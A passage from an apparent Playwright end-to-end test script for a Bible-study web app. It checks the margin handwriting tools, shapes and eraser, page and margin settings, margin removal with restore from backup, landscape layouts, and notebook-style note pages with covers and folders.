 p.evaluate("__vbApp.setState({ver:'BSB'})");p.evaluate("__vbApp.openPassage('Daniel',5,2)");p.locator('.cmj [data-v="2"][data-vmk]').wait_for();assert not p.locator('.cmj [data-v="1"][data-vmk]').count()
 # the Margin Bible says 1-3 too, and no word moves: with the label taken away, every line stands where it was
 p.evaluate("()=>{__vbApp.setState({ver:'HIL',layout:'single'});__vbApp.openPassage('Daniel',5)}");p.wait_for_function("__vbApp.state.ver==='HIL'");p.wait_for_timeout(1500);p.evaluate("__vbApp.mbOpen()");p.locator('.mb-l sup[data-j]').first.wait_for(state='attached')
 m=p.evaluate("()=>{const L=[...document.querySelectorAll('.mb-l')],at=()=>L.map(e=>{const R=document.createRange();R.selectNodeContents(e.lastChild);const r=R.getBoundingClientRect();return r.left+','+r.top}).join(' '),J=L.map(e=>e.querySelector('sup[data-j]')).filter(Boolean),t=J.map(e=>e.dataset.j),was=at();J.forEach(e=>{e.removeAttribute('data-j');e.className=''});return [t,was===at()]}")
 assert m==[['1\u20133','24\u201325'],True],m
 assert 'gone' in p.evaluate("()=>__vbApp._mb.fns().join.toString()"),'mbJoin must merge margin pages'
 print('Joined verses: one piece in Compare, each verse once',flush=True);c.close()
 # One writing bar: on a phone the pens stay when a shape is chosen, every shape draws, the eraser takes only what it rubs; Drawing has the same bar
 c,p=init(b)
 bar=lambda n:p.locator('.mb-wb').get_by_role('button',name=re.compile('^'+n));ink=lambda:p.evaluate("()=>__vbApp._mb.rec.ink.flat().map(s=>s.k||s.t)")
 def drag(x,y,x2,y2):p.mouse.move(x,y);p.mouse.down();p.mouse.move((x+x2)/2,(y+y2)/2,steps=4);p.mouse.move(x2,y2,steps=4);p.mouse.up();p.wait_for_timeout(120)
 p.evaluate("__vbApp.openPassage('Daniel',5)");p.locator('.rscroll [data-v="5"]').first.wait_for();p.evaluate("__vbApp.mbOpen()");p.get_by_text('Start writing').click();bar('Shapes').wait_for();r=p.locator('.mb-l').nth(3).bounding_box();x,y=r['x']+30,r['y']+30
 assert bar('Pen').count()==3 and all(e.is_visible() for e in bar('Pen').all());drag(x,y,x+140,y+4)
 # the color row: the color in use has a ring, a tap changes it, it leaves while writing and a dot brings it back
 row=lambda:p.locator('.mb-cr button');assert row().count()==1 and row().get_attribute('aria-label').startswith('Colors, now');row().click();assert p.locator('.mb-cr .crc button').count()==6 and p.locator('.mb-cr .crw button').count()==5 and p.locator('.mb-cr [aria-pressed="true"]').count()==2
 p.locator('.mb-cr .crw button').last.click();assert p.evaluate('__vbApp._mb.pn().w')==7.5;p.locator('.mb-cr .crw button').first.click();assert p.evaluate('__vbApp._mb.pn().w')==.8
 p.locator('.mb-cr').get_by_role('button',name='Green',exact=True).click();assert p.locator('.mb-cr .crc [aria-pressed="true"]').get_attribute('aria-label').startswith('Green, in use');p.locator('.mb-cr .crc [aria-pressed="true"]').click();p.get_by_text('Pen color').wait_for();b0=p.locator('.mb-pan').bounding_box();assert b0['x']>=0 and b0['x']+b0['width']<=390,b0;p.locator('.mb-pan').get_by_role('button',name='Done').click()
 for i,(n,k) in enumerate((('Line','line'),('Arrow','arrow'),('Two ways','dbl'),('Box','box'),('Circle','circle'),('Triangle','tri'),('Bracket','brack'))):
  bar('Shapes').click();p.locator('.mb-pan').get_by_role('button',name=n,exact=True).click();assert bar('Pen').count()==3 and bar('Shapes').get_attribute('aria-label')=='Shapes, now '+n;drag(x,y+30+i*48,x+140,y+66+i*48);assert ink()[-1]==k,(n,ink())
 bar('Eraser').click();drag(x+70,y+165,x+70,y+180);assert 'box' not in ink() and ink().count('pen')==3,ink();bar('Undo').click();assert 'box' in ink() and len(ink())==8,ink()
 drag(x+70,y-8,x+70,y+12);assert ink().count('pen')==2 and len(ink())==9,ink();bar('Eraser').click();assert p.locator('.mb-pan').get_by_text('Whole line').count()==0;bar('Eraser').click()
 bar('Eraser').click();p.locator('.mb-pan').get_by_role('button',name=re.compile('^Clear')).click();p.locator('.mb-pan').get_by_role('button',name=re.compile('^Tap again')).click();assert ink()==[]
 assert p.evaluate("()=>{const r=document.querySelector('.mb');r.scrollTop=60;return r.scrollTop}")==0,'the Margin Bible must not slide up'
 # the tool in use stands higher than the others, and every tool is drawn
 y=lambda n:p.locator('.mb-wb .tl').nth(n).locator('.mb-tl3').bounding_box()['y'];bar('Pen').nth(1).click();p.wait_for_timeout(300);assert y(0)-y(1)>10 and abs(y(0)-y(2))<1,(y(0),y(1),y(2));assert p.locator('.mb-wb .tl .mb-tl3').count()==7
 bar('Undo').click();assert len(ink())==9;p.evaluate("__vbApp.goTab('notes')");p.locator('.mb').wait_for(state='detached')
 p.get_by_role('button',name='New',exact=True).last.click();p.get_by_text('Note',exact=True).last.click();p.locator('.ned').wait_for();p.get_by_role('button',name='Draw or write by hand').click();p.locator('.ndraw-host .mb-wb').wait_for()
 st=lambda:p.evaluate("()=>__vbApp._nedDraw.strokes.length");drag(60,150,300,170);bar('Shapes').click();p.locator('.ndraw-host .mb-pan').get_by_role('button',name='Arrow',exact=True).click();drag(80,220,280,320);assert st()==3
 bar('Eraser').click();drag(180,262,180,278);assert p.evaluate("__vbApp._nedDraw.strokes.map(s=>s.t).join()")=='pen,pen,pen,eraser';bar('Undo stroke').click();assert st()==3;p.get_by_role('button',name='Done',exact=True).last.click();p.locator('.ned figure.ndraw svg').wait_for();assert p.locator('.ned figure.ndraw svg path').count()==3
 print('One writing bar: pens stay, seven shapes, rubbing out, Drawing the same',flush=True);c.close()
 # The look of a Margin Bible page: old writing stays, a mark locks the look, a clean copy is a page of its own, each margin has its width, a shape takes any color and width
 print('Page look: old copy kept, locked by a mark, clean copy, own margins, shape color and width')
 c,p=init(b,'white',390);p.evaluate("localStorage.setItem('verbo-mb',JSON.stringify({side:'right',mw:150,size:'l',set:1}))");p.evaluate("__vbApp.openPassage('Daniel',5)");p.wait_for_timeout(900);p.evaluate("__vbApp.mbOpen()");mbk=lambda:p.evaluate("[__vbApp._mb.rkey,__vbApp._mb.locked()]")
 p.wait_for_function("__vbApp._mb&&__vbApp._mb.rkey");assert mbk()==['mb/BSB/l/26/5',False],mbk()
 p.evaluate("(()=>{const m=__vbApp._mb,o=m.pg[0];m.put(o,[{i:'aa1',t:'pen',c:'blue',w:2,p:[20,200,60,220]}],[]);return m.flush()})()");lines=p.evaluate("JSON.stringify(__vbApp._mb.rec.lines)")
 p.evaluate("(()=>{const m=__vbApp._mb;m.pref({f:1,fs:22,ls:200});m.go('Daniel',6)})()");p.wait_for_function("(__vbApp._mb.rkey||'')=='mb/BSB/f1-22-200/26/6'")
 p.evaluate("__vbApp._mb.go('Daniel',5)");p.wait_for_function("(__vbApp._mb.rkey||'')=='mb/BSB/l/26/5'");assert lines==p.evaluate("JSON.stringify(__vbApp._mb.rec.lines)") and mbk()[1]
 pan=p.locator('.mb-pan');p.evaluate("__vbApp._mb.panel('set')");assert p.locator('.mb-lk').count()==1 and pan.get_by_role('slider',name='Text size').count()==0
 assert pan.get_by_role('button',name='Start a clean copy').count()==0 and p.locator('.mb-th button').count()==3
 # a second, older page of the same chapter from before: one card in Journal, the older one under it, and the filters
 p.evaluate("""async()=>{const m=__vbApp._mb,f=m.fns(),X=JSON.parse(localStorage.getItem('verbo-mbx')||'{}');for(const [v,b,c,t,at] of [['BSB','Daniel',5,'f6-20-162',9],['BSB','Daniel',5,'cm',10],['BSB','Proverbs',4,'s',11],['KJV','Daniel',5,'m',12]]){const o=Object.create(m);o.P=Object.assign({},m.P,{side:t[0]=='c'?'mid':'right'});o.ver=v;o.b=b;o.c=c;o.tok=t;o.src=null;await o.words1(m._ld);const r=o.clean0();r.ink[0]=[{i:'zz'+at,t:'pen',c:'blue',w:3,p:[30,60,90,120]}];r.at=Date.now()-at*864e5;const k=['mb',v,t,o.bi(),c].join('/');await f.db.put('meta',k,r);X[k]=1}localStorage.setItem('verbo-mbx',JSON.stringify(X));m.src=null;m.cp=null;await m.load()}""")
 p.wait_for_function("(__vbApp._mb.rkey||'')=='mb/BSB/l/26/5'&&__vbApp._mb.cps.length==3");p.evaluate("__vbApp._mb.panel('set')");assert p.locator('.mb-cps button').count()==3;p.locator('.mb-cps button').filter(has_text='Center').click();p.wait_for_function("(__vbApp._mb.rkey||'')=='mb/BSB/cm/26/5'&&__vbApp._mb.mid");p.locator('.mb-cps button').filter(has_text='Literata, size 20').click();p.wait_for_function("(__vbApp._mb.rkey||'')=='mb/BSB/l/26/5'&&!__vbApp._mb.mid")
 pan.get_by_role('button',name='Both').click();pan.get_by_role('slider',name='Left margin').focus();p.keyboard.press('Home');p.wait_for_function("__vbApp._mb.L==60&&__vbApp._mb.Rr==150")
 pan.get_by_role('switch',name='I write with my left hand').click();assert p.locator('.mb.lefty').count()==1;p.evaluate("__vbApp._mb.panel(null)")
 p.evaluate("(()=>{const m=__vbApp._mb,o=m.pg[0];m.put(o,[{i:'sh1',t:'pen',k:'circle',c:'blue',w:2,p:[20,200,90,270]}],m.rec.ink[0]);m.choose(o,'sh1')})()");fb=p.locator('.mb-fb');shp=lambda:p.evaluate("__vbApp._mb.rec.ink[0].map(s=>[s.c,s.w])")
 fb.get_by_role('button',name='Color',exact=True).click();fb.locator('.mb-pg9 button').nth(13).click();assert shp()[0][0].startswith('#'),shp()
 fb.get_by_role('button',name='Back').click();fb.get_by_role('button',name='Thickness').click();fb.get_by_role('slider').focus();p.keyboard.press('End');assert shp()[0][1]==9,shp()
 fb.get_by_role('button',name='Back').click();fb.get_by_role('button',name='Delete').click();assert shp()==[] and p.locator('.mb-fr').count()==0
 p.evaluate("(()=>{const m=__vbApp._mb,o=m.pg[0];m.put(o,[{i:'aa9',t:'pen',c:'blue',w:2,p:[20,200,60,220]}],[]);return m.flush()})()");p.evaluate("__vbApp.back()");p.wait_for_timeout(500);p.evaluate("__vbApp.goTab('notes')");p.get_by_role('tab',name='Margins').click();p.locator('.mgr').nth(2).wait_for();cards=lambda:p.locator('.mgr b').all_inner_texts();assert cards()==['Daniel 5','Proverbs 4','Daniel 5'],cards()
 p.get_by_role('button',name='Show 2 older pages').click();p.wait_for_timeout(200);assert len(cards())==5;p.get_by_label('Filter by version').select_option(index=1);p.wait_for_timeout(200);assert cards()==['Daniel 5','Proverbs 4'],cards();p.get_by_label('Filter by book').select_option(label='Proverbs (1)');p.wait_for_timeout(200);assert cards()==['Proverbs 4'];p.get_by_role('button',name='Clear',exact=True).click();p.wait_for_timeout(200);assert len(cards())==3
 # taking the margin off one chapter: all its pages go together to Recently deleted, the same chapter in another version stays, Undo and a backup bring them back with their margins
 tr=lambda:p.evaluate("(__vbApp.state.ntrash||[]).map(n=>[n.title,Object.keys(n.mg||{}).length])");keys=lambda:p.evaluate("Object.keys(JSON.parse(localStorage.getItem('verbo-mbx'))).filter(k=>/26.5$/.test(k)).sort().join()")
 off=lambda:(p.get_by_role('button',name='Remove the margin from Daniel 5 (BSB)').click(),p.locator('.sheet').get_by_text('Remove the margin from Daniel 5 (BSB)?').wait_for(),p.locator('.sheet').get_by_role('button',name='Remove',exact=True).click(),p.get_by_text('Removed the margin from Daniel 5 (BSB)').wait_for())
 k0=keys();assert k0.count('BSB')==3,k0;off();assert cards()==['Proverbs 4','Daniel 5'] and keys()=='mb/KJV/m/26/5' and tr()==[['Daniel 5 (BSB) margin',3]],(cards(),keys(),tr())
 p.get_by_role('button',name='Undo',exact=True).last.click();p.get_by_text('Margin restored').wait_for();assert keys()==k0 and tr()==[];off()
 gone=p.evaluate("__vbApp.state.ntrash");gone[0]['mg'].update({'mb/BSB/m/26/9':{'lines':'bad'},'notes':[1]});p.context.close();c,p=init(b,'white',390);p.on('dialog',lambda d:d.accept())
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click()
 with p.expect_event('domcontentloaded',timeout=30000):p.locator('#vb-in-restore').set_input_files({'name':'qa.json','mimeType':'application/json','buffer':json.dumps({'app':'verbo','kind':'backup','v':1,'meta':{'ntrash':gone},'works':{},'files':{},'local':{}}).encode()})
 p.wait_for_function("window.__vbApp&&(__vbApp.state.ntrash||[]).length==1");assert tr()==[['Daniel 5 (BSB) margin',3]],tr();p.wait_for_timeout(1200);p.evaluate("__vbApp.setState({overlay:null});__vbApp.push('ntrash')");p.get_by_role('button',name='Restore',exact=True).last.click();p.get_by_text('Margin restored').wait_for();assert keys()==k0.replace(',mb/KJV/m/26/5','') and tr()==[]
 # each chapter keeps its own margins; a new one starts with those used last. The way out is also at the end of Page and margins
 p.evaluate("__vbApp.openPassage('Daniel',5)");p.wait_for_timeout(900);p.evaluate("__vbApp.mbOpen()");m=lambda:p.evaluate("(()=>{const m=__vbApp._mb;return [m.P.side,m.mw('l'),m.mw('r'),m.locked()]})()");p.wait_for_function("(__vbApp._mb&&__vbApp._mb.rkey||'')=='mb/BSB/l/26/5'");assert m()[1:]==[60,150,True],m();s5=m()
 p.evaluate("__vbApp._mb.go('Daniel',6)");p.wait_for_function("(__vbApp._mb.rkey||'').endsWith('/26/6')");p.evaluate("(()=>{const m=__vbApp._mb;m.pref({side:'left'});m.mw('l',222);m.pref()})()");p.evaluate("__vbApp._mb.go('Daniel',7)");p.wait_for_function("(__vbApp._mb.rkey||'').endsWith('/26/7')");assert m()[:2]==['left',222],m();p.evaluate("__vbApp._mb.go('Daniel',5)");p.wait_for_function("(__vbApp._mb.rkey||'').endsWith('/26/5')");assert m()==s5,(m(),s5)
 p.evaluate("__vbApp._mb.first=false;__vbApp._mb.panel('set')");p.get_by_role('button',name='Remove the margin from this chapter').click();p.locator('.mb-pan').get_by_role('button',name='Remove',exact=True).click();p.get_by_text('Margin removed').wait_for();assert not m()[3] and keys()=='' and len(tr())==1
 # a phone stays upright, a tablet turns
 assert p.locator('link[rel=manifest]').get_attribute('href')=='manifest.webmanifest';p.context.close();c=b.new_context(viewport={'width':1180,'height':820},screen={'width':1180,'height':820},service_workers='block');p=c.new_page();p.goto(URL);assert p.locator('link[rel=manifest]').get_attribute('href')=='manifest-tablet.webmanifest';c.close()
 # Turned sideways: a phone has the menu at the left and nothing below the screen, a devotion shows the verse beside the writing, the tools stand at the side, a drawing stays whole
 print('Turned sideways: phone layout, devotion, Margin Bible, Drawing')
 c,p=init(b,'white',390);p.set_viewport_size({'width':844,'height':390});p.wait_for_function("document.documentElement.hasAttribute('data-ls')")
 box=lambda q:p.evaluate("q=>{const r=document.querySelector(q).getBoundingClientRect();return [r.left,r.top,r.right,r.bottom].map(Math.round)}",q);n=box('.rnav');assert n[0]==0 and n[2]<=70 and n[3]==390 and box('.vb')[3]==390 and p.locator('.rnav .navb').last.bounding_box()['y']+p.locator('.rnav .navb').last.bounding_box()['height']<=390,n
 p.evaluate("__vbApp.goTab('notes')");p.get_by_role('button',name=re.compile('^Write SOAP')).first.click();p.locator('.ned-lft .ned-src').wait_for();p.wait_for_timeout(400);v,w=box('.ned-lft .ned-src'),box('.ned-host');assert v[2]<=w[0] and box('.ned-page')[:1]==[0] and box('.ned-bar')[3]<=390,(v,w)
 p.set_viewport_size({'width':390,'height':844});p.wait_for_function("!document.documentElement.hasAttribute('data-ls')");assert box('.ned-lft .ned-src')[3]<=box('.ned-host')[1] and box('.ned-bar')[3]<=844;c.close()
 c,p=init(b,'white',390);p.evaluate("localStorage.setItem('verbo-mb',JSON.stringify({side:'right',set:1}))");p.evaluate("__vbApp.openPassage('Daniel',5)");p.wait_for_timeout(900);p.evaluate("__vbApp.mbOpen()");p.wait_for_function("__vbApp._mb&&__vbApp._mb.rkey");p.evaluate("__vbApp._mb.view.scrollTop=1500")
 top="()=>{const m=__vbApp._mb,t=m.view.getBoundingClientRect().top;return m.pg.findIndex(o=>o.n.getBoundingClientRect().bottom>t+24)}";i0=p.evaluate(top);p.set_viewport_size({'width':844,'height':390});p.wait_for_function("__vbApp._mb.root.classList.contains('sh')");p.wait_for_timeout(200);assert p.evaluate("__vbApp._mb.edge()")=='r' and abs(p.evaluate(top)-i0)<=1 and box('.mb-wb')[3]<=390,(i0,p.evaluate(top))
 p.evaluate("__vbApp._mb.setLefty(true)");assert p.evaluate("__vbApp._mb.edge()")=='l';c.close()
 c,p=init(b,'white',390);p.evaluate("__vbApp.goTab('notes')");p.get_by_role('button',name='New',exact=True).last.click();p.get_by_text('Note',exact=True).last.click();p.locator('.ned-page').get_by_role('button',name=re.compile('^Draw')).first.click();p.locator('.ndraw-host canvas').wait_for();p.evaluate("(()=>{const a=__vbApp;a._nedDraw.strokes.push({t:'pen',c:'ink',w:3,p:[[60,100,.5],[300,600,.5]]});a.nedDrawPaint()})()")
 p.set_viewport_size({'width':844,'height':390});p.wait_for_function("__vbApp._nedDrawZ<.7");assert p.evaluate("614*__vbApp._nedDrawZ<=document.querySelector('.ndraw-host').clientHeight+1") and p.locator('.pbh.sh.er').count()==1 and box('.pbh .mb-wb')[3]<=390;c.close()
 # Write big: the tall page and the strip use the same bar as the page
 print('Write big: the same tools, tall and as a strip')
 c,p=init(b,'white',390);p.evaluate("localStorage.setItem('verbo-mb',JSON.stringify({side:'right',set:1,bf:1,fw1:1}))");p.evaluate("__vbApp.openPassage('Daniel',5)");p.wait_for_timeout(900);p.evaluate("__vbApp.mbOpen()");p.wait_for_function("__vbApp._mb&&__vbApp._mb.rkey");p.evaluate("__vbApp._mb.bigOpen()");p.locator('.mb-fw').wait_for()
 tool=lambda n:p.locator('.mb-wb').get_by_role('button',name=re.compile('^'+n));ink=lambda:p.evaluate("__vbApp._mb.rec.ink.flat().map(s=>s.k||s.t)")
 def pull(x,y,x2,y2): p.mouse.move(x,y);p.mouse.down();p.mouse.move((x+x2)/2,(y+y2)/2,steps=4);p.mouse.move(x2,y2,steps=4);p.mouse.up()
 pull(60,330,300,336);p.locator('.mb-cr.dot button').click();p.locator('.mb-cr .crw button').last.click();pull(60,380,300,386);assert ink()==['pen','pen'] and p.evaluate("(()=>{const a=__vbApp._mb.rec.ink.flat();return a[1].w>a[0].w*2})()")
 tool('Shapes').click();p.locator('.mb-pan').get_by_role('button',name='Circle').click();pull(80,440,220,520);assert ink()[-1]=='circle';tool('Underline').click();pull(60,560,300,566);assert ink()[-1]=='ul'
 tool('Eraser').click();pull(180,310,180,400);assert len(ink())==6,ink();tool('Undo').click();assert len(ink())==4
 p.get_by_role('button',name='Smaller').click();p.locator('.mb-bs').wait_for();assert p.locator('.mb-fw').count()==0;tool('Shapes').click();p.locator('.mb-pan').get_by_role('button',name='Box').click();p.locator('.mb-bs').wait_for();q=p.locator('.mb-bs').bounding_box();pull(q['x']+40,q['y']+20,q['x']+120,q['y']+80);assert ink()[-1]=='box' and p.locator('.mb-bs').count()==1,ink();c.close()
 # A note as an open notebook on a tablet: two pages held sideways, one upright, writing that keeps its place, and the note's own text unchanged
 print('Notebook: pages, typing on, handwriting, turning, plain look again')
 c=b.new_context(viewport={'width':1180,'height':820},screen={'width':1180,'height':820},service_workers='block',reduced_motion='reduce');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');localStorage.setItem('verbo-nkt','1')");p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notes");p.wait_for_timeout(1500)
 p.evaluate("""()=>new Promise(r=>__vbApp.setState({notes:[{id:'q1',kind:'note',title:'First',html:'<h2>One</h2><p>Text</p><figure class="ndraw" contenteditable="false"><svg viewBox="0 0 300 100"><path d="M0 0h9"/></svg></figure><p>After</p>',body:'Text',createdAt:2000000000000,updatedAt:2},{id:'q2',kind:'note',title:'Second',html:'<p>Other</p>',body:'Other',createdAt:1000000000000,updatedAt:1}]},r))""")
 p.evaluate("__vbApp.goTab('notes')");p.wait_for_timeout(400);p.evaluate("__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes.find(n=>n.id=='q1'))})");p.get_by_role('button',name='Open as a notebook').click();p.wait_for_function("document.documentElement.hasAttribute('data-nbk')&&document.querySelector('.nbk svg')");p.wait_for_timeout(700)
 nb=lambda:p.evaluate("[__vbApp.nbkGeo().c,__vbApp.nbkUsed(),__vbApp.state.nbkP,__vbApp.state.edit.id]");rows=lambda:p.evaluate("[...__vbApp._nedEl.children].map(x=>{const g=__vbApp.nbkGeo(),r=x.getBoundingClientRect(),b=x.closest('.ned-body').getBoundingClientRect();return Math.abs((r.top-b.top)/g.lh%1-.5)>.45})")
 assert nb()==[2,2,0,'q1'] and not p.locator('.rnav').is_visible(),nb();assert all(rows()),'text must stand on the lines';assert 'style=' not in p.evaluate("__vbApp._nedEl.innerHTML")
 p.mouse.click(300,700);p.keyboard.press('Enter')
 for i in range(44):p.keyboard.type('Row %d'%i);p.keyboard.press('Enter')
 p.wait_for_function("__vbApp.state.nbkP==1");assert nb()[1]==3,nb();p.get_by_role('button',name=re.compile('Back one page$')).click();p.wait_for_function("__vbApp.state.nbkP==0")
 p.get_by_role('button',name=re.compile('Next page$')).click();p.wait_for_function("__vbApp.state.nbkP==1");p.evaluate("__vbApp.nkStart()");p.locator('.ned figure.nink').last.wait_for();p.wait_for_timeout(400);assert p.evaluate("[...document.querySelectorAll('.ned figure.nink')].every(f=>{const a=__vbApp.nbkAt(f.getBoundingClientRect());return a.r + +f.dataset.n<=__vbApp.nbkGeo().n})"),'no piece may be longer than its page'
 p.mouse.move(760,400);p.mouse.down();p.mouse.move(800,430);p.mouse.move(860,400);p.mouse.up();at=lambda:p.evaluate("[...document.querySelectorAll('.ned figure.nink svg>g:last-of-type>g')].map(g=>{const r=g.getBoundingClientRect();return [r.left,r.top,r.width].map(Math.round).join()}).join('|')");a=at();assert a;y=p.evaluate("__vbApp.nbkGeo().y+(__vbApp.nbkGeo().n-1)*__vbApp.nbkGeo().lh+4")
 for x in (690,740,790):p.mouse.move(x,y);p.mouse.down();p.mouse.move(x+20,y+34);p.mouse.up()
 a2=at();assert a2.startswith(a) and len(a2.split('|'))==4,('writing on the last line must not move',a,a2);a=a2;p.evaluate("__vbApp.nkOff()");p.wait_for_timeout(900);assert at()==a,(a,at())
 p.set_viewport_size({'width':820,'height':1180});p.wait_for_function("__vbApp.nbkGeo().c==1&&document.querySelector('.nbk-1')");p.wait_for_timeout(500);p.set_viewport_size({'width':1180,'height':820});p.wait_for_function("__vbApp.nbkGeo().c==2&&!document.querySelector('.nbk-1')");p.wait_for_timeout(500);assert at()==a,(a,at())
 p.get_by_role('button',name='Pages',exact=True).click();p.locator('.nbk-l button').filter(has_text='Second').click();p.wait_for_function("__vbApp.state.edit&&__vbApp.state.edit.id=='q2'&&document.querySelector('.nbk svg')");p.wait_for_timeout(500);assert 'nink' in p.evaluate("__vbApp.state.notes.find(n=>n.id=='q1').html")
 # cover for all notes, paper for each note; the text stays where it is
 pos=lambda:p.evaluate("[...__vbApp._nedEl.children].map(x=>Math.round(x.getBoundingClientRect().top)).join()");y0=pos();p.get_by_role('button',name='More',exact=True).click();p.get_by_role('menuitem',name='Cover and paper').click();q=p.locator('.nbk-q');assert q.get_by_role('button',name='Lined').get_attribute('aria-pressed')=='true'
 q.get_by_role('button',name='Green linen').click();q.get_by_role('button',name='Dotted').click();p.wait_for_function("document.querySelector('.nbk svg path[stroke-linecap=round]')&&!document.querySelector('.nbk svg path[stroke-dasharray]')&&document.querySelector('.nbk svg image').getAttribute('href').includes('linen')");assert pos()==y0 and q.get_by_role('button',name='Dotted').get_attribute('aria-pressed')=='true'
 p.wait_for_function("__vbApp.state.notes.find(n=>n.id=='q2').bp=='d'");p.get_by_role('button',name='Close cover and paper').click();p.evaluate("__vbApp.nbkGoto(__vbApp.state.notes.find(n=>n.id=='q1'))");p.wait_for_function("__vbApp.state.edit&&__vbApp.state.edit.id=='q1'&&document.querySelector('.nbk svg image')&&document.querySelector('.nbk svg image').getAttribute('href').includes('linen')&&!document.querySelector('.nbk svg path[stroke-linecap=round]')");p.evaluate("__vbApp.nbkGoto(__vbApp.state.notes.find(n=>n.id=='q2'))");p.wait_for_function("__vbApp.state.edit&&__vbApp.state.edit.id=='q2'&&document.querySelector('.nbk svg path[stroke-linecap=round]')");p.wait_for_timeout(500)
 p.get_by_role('button',name='More',exact=True).click();p.get_by_role('menuitem',name='Plain look').click();p.wait_for_function("!document.documentElement.hasAttribute('data-nbk')");assert p.locator('.nbk').count()==0 and p.locator('.ned').inner_text().strip()=='Other';c.close()
 # Separate notebooks: a main folder has its own cover, paper and pages, a folder in it belongs to it, a new page starts in it
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');localStorage.setItem('verbo-nkt','1');localStorage.setItem('verbo-nbk','1');if(!localStorage.getItem('verbo-folders'))localStorage.setItem('verbo-folders',JSON.stringify([{id:'fs',n:'Sermons',p:null},{id:'fa',n:'Advent',p:'fs'},{id:'fp',n:'Prayer',p:null}]))");p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.wait_for_timeout(900)
 p.evaluate("new Promise(r=>__vbApp.setState({nbk:true,notes:[['m1',0,5],['s1','fs',4],['p1','fp',3],['s2','fa',2],['m2',0,1]].map(x=>({id:x[0],kind:'note',title:x[0],html:'<p>'+x[0]+'</p>',body:x[0],fold:x[1]||undefined,createdAt:x[2]*1e11,updatedAt:1}))},r))")
 opn=lambda i:(p.evaluate("()=>{const a=__vbApp;if(a.state.stack.length)document.querySelector('.ned-page .hd [aria-label=\"Back\"]').click()}"),p.wait_for_function("!__vbApp.state.stack.length"),p.evaluate("__vbApp.goTab('notes')"),p.wait_for_timeout(300),p.evaluate("i=>__vbApp.push('note',{edit:Object.assign({},__vbApp.state.notes.find(n=>n.id===i))})",i),p.wait_for_function("i=>(__vbApp.state.edit||{}).id===i&&document.querySelector('.nbk svg')",arg=i));own=lambda:p.evaluate("[__vbApp.nbkNotes().map(n=>n.id).join(),__vbApp.nbkCov(),document.querySelector('.ned-ht .pg-title').textContent]")
 opn('s2');assert own()==['s1,s2','b','Sermons'],own();p.get_by_role('button',name='More',exact=True).click();p.get_by_role('menuitem',name='Cover and paper').click();q=p.locator('.nbk-q');assert 'Cover of Sermons' in q.inner_text();q.get_by_role('button',name='Black leather').click();q.get_by_role('button',name='Dotted').click();p.get_by_role('button',name='Close cover and paper').click(position={'x':20,'y':700});assert own()[1]=='k'
 opn('m1');assert own()==['m1,m2','b','My notebook'],own();opn('p1');assert own()==['p1','b','Prayer'],own();opn('s1');assert own()[1]=='k';p.get_by_role('button',name=re.compile('^Pages')).click();m=p.locator('.nbk-l');assert '2 notes' in m.inner_text() and m.get_by_role('menuitem').count()==3;m.get_by_role('menuitem',name='New page').click()
 p.wait_for_function("__vbApp.state.edit&&__vbApp.state.edit.fold==='fs'&&__vbApp.state.edit.bp==='d'&&__vbApp.nbkCov()==='k'");assert p.evaluate("JSON.parse(localStorage.getItem('verbo-folders')).map(f=>[f.cv,f.bp].join()).join('|')")=='k,d|,|,' and p.evaluate("localStorage.getItem('verbo-nbkc')") is None;print('Separate notebooks: cover, paper, pages and new pages of a main folder',flush=True);c.close()
 # The shelf: covers in Journal, a tap opens a notebook at the last open note, its menu, and the look only for the visit when it is off
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');localStorage.setItem('verbo-nkt','1');if(!localStorage.getItem('verbo-folders'))localStorage.setItem('verbo-folders',JSON.stringify([{id:'fs',n:'Sermons',p:null,cv:'k'},{id:'fa',n:'Advent',p:'fs'},{id:'fp',n:'Prayer',p:null}]))");p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.wait_for_timeout(900)
 p.evaluate("new Promise(r=>__vbApp.setState({notes:[['m1',0,5],['s1','fs',4],['s2','fa',2]].map(x=>({id:x[0],kind:'note',title:x[0],html:'<p>'+x[0]+'</p>',body:x[0],fold:x[1]||undefined,createdAt:x[2]*1e11,updatedAt:1}))},r))");p.evaluate("__vbApp.goTab('notes')")
 p.get_by_role('button',name='Notebooks and folders').click();cv=lambda:p.locator('.nbso').evaluate_all("l=>l.map(x=>x.innerText.replace(/\\s+/g,' ').trim())");assert cv()==['My notebook 1 note','Prayer Empty','Sermons 2 notes','New notebook'],cv()
 isat=lambda i:p.wait_for_function("i=>(__vbApp.state.edit||{}).id===i&&__vbApp.state.stack.length===1&&document.querySelector('.nbk svg')",arg=i);bk=lambda:(p.locator('.ned-page .hd').get_by_role('button',name='Back',exact=True).click(),p.wait_for_function("!__vbApp.state.stack.length&&!__vbApp.state.nbk&&document.querySelector('.nbsg')"));sermons=lambda:p.locator('.nbso',has_text='Sermons').click()
 sermons();isat('s1');p.get_by_role('button',name=re.compile('^Pages')).click();p.locator('.nbk-l').get_by_role('menuitem',name='s2').click();isat('s2');bk();sermons();isat('s2');bk();assert p.evaluate("localStorage.getItem('verbo-nbk')")!='1'
 p.locator('.nbso',has_text='Prayer').click();p.wait_for_function("__vbApp.state.stack.length&&__vbApp.state.edit.fold==='fp'&&__vbApp.nbkOn()");bk()
 p.get_by_role('button',name='Options for My notebook').click();q=p.get_by_role('dialog',name='My notebook');assert q.get_by_text('Delete notebook').count()==0;q.get_by_role('button',name='Green linen').click();q.get_by_role('button',name='Close').click();assert p.evaluate("[__vbApp.nbkCov(null),__vbApp.nbkCov(__vbApp.nfGet('fs')),__vbApp.nbkCov(__vbApp.nfGet('fp'))].join()")=='g,k,g'
 p.get_by_role('button',name='New notebook').click();p.get_by_role('textbox',name='Notebook name').fill('Family');p.get_by_role('button',name='Create notebook').click();p.wait_for_function("document.querySelectorAll('.nbso').length===5")
